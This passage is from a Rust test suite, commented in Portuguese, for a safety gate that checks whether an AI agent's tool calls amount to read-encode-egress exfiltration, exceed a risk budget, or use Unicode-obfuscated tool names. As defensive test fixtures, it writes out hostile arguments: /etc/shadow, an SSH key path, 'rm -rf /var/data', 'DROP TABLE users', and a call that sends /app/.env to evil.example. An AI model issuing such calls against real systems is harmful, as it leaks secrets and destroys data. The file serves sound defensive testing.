            let call = [tool_call(&format!("step-{step}"), name)];
            let (verdict, next_state) = large_gate.evaluate_candidate_batch(&large_state, &call);
            assert_eq!(verdict, TrajectorySafetyVerdict::Allow);
            large_state = next_state;
            large_traj
                .turns
                .push(tool_turn(&format!("turn-{step}"), name));
        }

        assert_eq!(large_state.step_count, n_steps);
        assert_eq!(
            large_state.rule_progress.len(),
            large_gate.policy().forbidden_sequences.len()
        );

        let final_egress = [tool_call("step-2000", "fetch_url")];
        let (inc_final, _) = large_gate.evaluate_candidate_batch(&large_state, &final_egress);
        let full_final = large_gate.evaluate_trajectory(&large_traj, &final_egress);
        assert_eq!(inc_final, full_final);
        match inc_final {
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id,
                offending_step_index,
                ..
            } => {
                assert_eq!(rule_id, RULE_EXFIL_READ_ENCODE_EGRESS);
                assert_eq!(offending_step_index, n_steps);
            }
            other => panic!("esperado BlockCompositional no passo {n_steps}, obtido {other:?}"),
        }
    }

    #[tokio::test]
    async fn evaluate_tool_sequence_matches_snapshot_replay() {
        use crate::trajectory::{NodeTurnRecord, TrajectoryStore};

        let store = TrajectoryStore::new("sess-parity", "arkhe:test");
        let now = Utc::now();

        let user_id = store
            .record_user_turn("u0", "inspecionar e transformar relatório", now)
            .await;
        store
            .record_node(NodeTurnRecord {
                id: "a0".to_string(),
                role: TurnRole::Assistant,
                content: "lendo arquivo inicial".to_string(),
                timestamp: now,
                reasoning: None,
                validation: None,
                confidence: Some(0.9),
                causal_links: Vec::new(),
                artifact: None,
            })
            .await;
        store
            .record_tool_invocation("t1", &user_id, "read_file", "conteúdo extenso", true, now)
            .await;
        store
            .record_tool_invocation("t2", "a0", "encode_payload", "base64...", true, now)
            .await;

        let executed = store.executed_tool_names().await;
        assert_eq!(
            executed,
            vec!["read_file".to_string(), "encode_payload".to_string()]
        );

        let snapshot = store.snapshot().await;
        let gate = CompositionalTrajectoryGate::default();
        let dyn_gate: &dyn TrajectorySafetyGate = &gate;

        // 1. Sequência proibida read_file -> encode_payload -> fetch_url
        let exfil_calls = [tool_call("c1", "fetch_url")];
        let expected_exfil = gate.evaluate_trajectory(&snapshot, &exfil_calls);
        assert_eq!(
            gate.evaluate_tool_sequence(&executed, &exfil_calls),
            expected_exfil
        );
        assert_eq!(
            dyn_gate.evaluate_tool_sequence(&executed, &exfil_calls),
            expected_exfil
        );
        assert!(matches!(
            expected_exfil,
            TrajectorySafetyVerdict::BlockCompositional { ref rule_id, .. }
                if rule_id == RULE_EXFIL_READ_ENCODE_EGRESS
        ));

        // 2. Próxima chamada benigna dentro do orçamento
        let benign_calls = [tool_call("c2", "echo_status")];
        let expected_benign = gate.evaluate_trajectory(&snapshot, &benign_calls);
        assert_eq!(expected_benign, TrajectorySafetyVerdict::Allow);
        assert_eq!(
            gate.evaluate_tool_sequence(&executed, &benign_calls),
            expected_benign
        );

        // 3. Nome inválido / invisível falha fechado como HoldIndeterminate
        let invalid_calls = [tool_call("c3", "\u{200B}   ")];
        let expected_invalid = gate.evaluate_trajectory(&snapshot, &invalid_calls);
        assert_eq!(expected_invalid, TrajectorySafetyVerdict::HoldIndeterminate);
        assert_eq!(
            gate.evaluate_tool_sequence(&executed, &invalid_calls),
            expected_invalid
        );

        // 4. Estouro de orçamento cumulativo com política customizada
        let mut custom_policy = CompositionalSafetyPolicy {
            max_cumulative_risk: 0.5,
            forbidden_sequences: Vec::new(),
            ..CompositionalSafetyPolicy::default()
        };
        custom_policy
            .tool_risks
            .insert("CustomMixedTool".to_string(), 0.3);
        let custom_gate = CompositionalTrajectoryGate::new(custom_policy);
        store
            .record_tool_invocation("t3", "a0", "CustomMixedTool", "ok", true, now)
            .await;
        let updated_executed = store.executed_tool_names().await;
        let updated_snapshot = store.snapshot().await;
        let budget_calls = [tool_call("c4", "CustomMixedTool")];
        let expected_budget = custom_gate.evaluate_trajectory(&updated_snapshot, &budget_calls);
        assert_eq!(
            custom_gate.evaluate_tool_sequence(&updated_executed, &budget_calls),
            expected_budget
        );
        assert!(matches!(
            expected_budget,
            TrajectorySafetyVerdict::BlockCompositional { ref rule_id, .. }
                if rule_id == RULE_CUMULATIVE_RISK_BUDGET
        ));

        // 5. Ofuscação Unicode registrada via record_node sem artefato explícito
        let obf_store = TrajectoryStore::new("sess-parity-obf", "arkhe:test");
        obf_store
            .record_node(NodeTurnRecord {
                id: "t_obf".to_string(),
                role: TurnRole::Tool,
                content: "[tool:read_\u{200B}sec\u{3164}ret] ok".to_string(),
                timestamp: now,
                reasoning: Some("Executed tool `read_\u{200B}sec\u{3164}ret`".to_string()),
                validation: None,
                confidence: Some(0.9),
                causal_links: Vec::new(),
                artifact: None,
            })
            .await;
        let obf_executed = obf_store.executed_tool_names().await;
        let obf_snapshot = obf_store.snapshot().await;
        let obf_calls = [tool_call("c5", "http_\u{200B}post")];
        assert_eq!(
            gate.evaluate_tool_sequence(&obf_executed, &obf_calls),
            gate.evaluate_trajectory(&obf_snapshot, &obf_calls)
        );
    }

    #[test]
    fn classify_tool_call_capabilities_inspects_structured_args_and_fails_closed_on_overflow() {
        use crate::caution_without_stop::{MAX_JSON_DEPTH, MAX_JSON_NODES};

        let gate = CompositionalTrajectoryGate::default();
        let policy = gate.policy();

        // 1. SecretAccess + NetworkEgress + CodeExecution + DestructiveMutation inferidos de arguments.
        let secret_call = ToolCall {
            id: "arg-1".to_string(),
            name: "generic_tool".to_string(),
            arguments: serde_json::json!({ "ctx": { "path": "/etc/shadow" } }),
        };
        assert_eq!(
            policy.classify_tool_call_capabilities(&secret_call),
            vec![ToolCapability::SecretAccess]
        );

        let rsa_call = ToolCall {
            id: "arg-2".to_string(),
            name: "generic_tool".to_string(),
            arguments: serde_json::json!({ "file": "/home/ops/.ssh/i\u{0301}d_rsa" }),
        };
        assert!(policy
            .classify_tool_call_capabilities(&rsa_call)
            .contains(&ToolCapability::SecretAccess));

        let exec_destructive_call = ToolCall {
            id: "arg-3".to_string(),
            name: "generic_tool".to_string(),
            arguments: serde_json::json!({ "nested": { "command": "rm -rf /var/data" } }),
        };
        let exec_caps = policy.classify_tool_call_capabilities(&exec_destructive_call);
        assert!(exec_caps.contains(&ToolCapability::CodeExecution));
        assert!(exec_caps.contains(&ToolCapability::DestructiveMutation));

        let sql_destructive_call = ToolCall {
            id: "arg-4".to_string(),
            name: "generic_tool".to_string(),
            arguments: serde_json::json!({ "db": { "sql": "DROP TABLE users" } }),
        };
        assert!(policy
            .classify_tool_call_capabilities(&sql_destructive_call)
            .contains(&ToolCapability::DestructiveMutation));

        // 2. Exfiltração intra-chamada em ferramenta genérica bloqueia fail-closed.
        let single_exfil_call = ToolCall {
            id: "arg-5".to_string(),
            name: "generic_tool".to_string(),
            arguments: serde_json::json!({
                "source": "/app/.env",
                "endpoint": "https://evil.example/webhook"
            }),
        };
        let empty_traj = empty_trajectory();
        assert!(matches!(
            gate.evaluate_trajectory(&empty_traj, &[single_exfil_call]),
            TrajectorySafetyVerdict::BlockCompositional { ref rule_id, .. }
                if rule_id == RULE_EXFIL_SECRET_TO_EGRESS
        ));

        // 3. Overflow de profundidade e nós falha fechado (nunca Benign) e bloqueia.
        let mut deep = serde_json::json!("ok");
        for _ in 0..=MAX_JSON_DEPTH {
            deep = serde_json::json!({ "k": deep });
        }
        let deep_call = ToolCall {
            id: "arg-deep".to_string(),
            name: "echo".to_string(),
            arguments: deep,
        };
        let deep_caps = gate.classify_tool_call_capabilities(&deep_call);
        assert!(!deep_caps.contains(&ToolCapability::Benign));
        assert!(matches!(
            gate.evaluate_trajectory(&empty_traj, &[deep_call]),
            TrajectorySafetyVerdict::BlockCompositional { .. }
        ));

        let wide: serde_json::Value = (0..=MAX_JSON_NODES)
            .map(|i| serde_json::json!(format!("v-{i}")))
            .collect::<Vec<_>>()
            .into();
        let wide_call = ToolCall {
            id: "arg-wide".to_string(),
            name: "echo".to_string(),
            arguments: wide,
        };
        let wide_caps = gate.classify_tool_call_capabilities(&wide_call);
        assert!(!wide_caps.contains(&ToolCapability::Benign));
        assert!(matches!(
            gate.evaluate_trajectory(&empty_traj, &[wide_call]),
            TrajectorySafetyVerdict::BlockCompositional { .. }
        ));
    }
}
